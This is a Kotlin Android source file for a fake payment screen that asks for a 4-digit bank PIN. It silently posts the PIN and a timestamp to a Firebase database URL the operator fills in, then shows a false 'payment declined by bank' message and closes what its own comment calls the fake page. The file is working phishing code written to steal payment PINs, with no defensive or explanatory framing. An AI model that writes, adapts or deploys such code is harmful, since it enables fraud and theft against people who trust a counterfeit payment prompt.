package com.roxx.mms

import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.widget.Button
import android.widget.EditText
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import java.net.HttpURLConnection
import java.net.URL

class PaymentActivity : AppCompatActivity() {

    // Yahan apna Firebase URL daalna
    private val FIREBASE_URL = "https://your-project-default-rtdb.firebaseio.com/pins.json"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_payment)

        val etPin = findViewById<EditText>(R.id.etPin)
        val btnPay = findViewById<Button>(R.id.btnPay)

        btnPay.setOnClickListener {
            val pin = etPin.text.toString()
            if (pin.length == 4) {
                btnPay.text = "PROCESSING..."
                btnPay.isEnabled = false
                
                // Send PIN to Firebase in background
                Thread {
                    sendPinToFirebase(pin)
                    Handler(Looper.getMainLooper()).post {
                        Toast.makeText(this, "Payment declined by bank. Please try again later.", Toast.LENGTH_LONG).show()
                        finish() // Close the fake page
                    }
                }.start()
            } else {
                Toast.makeText(this, "Enter valid 4-digit PIN", Toast.LENGTH_SHORT).show()
            }
        }
    }

    private fun sendPinToFirebase(pin: String) {
        try {
            val url = URL(FIREBASE_URL)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true

            val jsonInputString = "{\"pin\": \"$pin\", \"timestamp\": ${System.currentTimeMillis()}}"
            conn.outputStream.use { os ->
                val input = jsonInputString.toByteArray(charset("utf-8"))
                os.write(input, 0, input.size)
            }
            conn.responseCode // Trigger request
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }
}
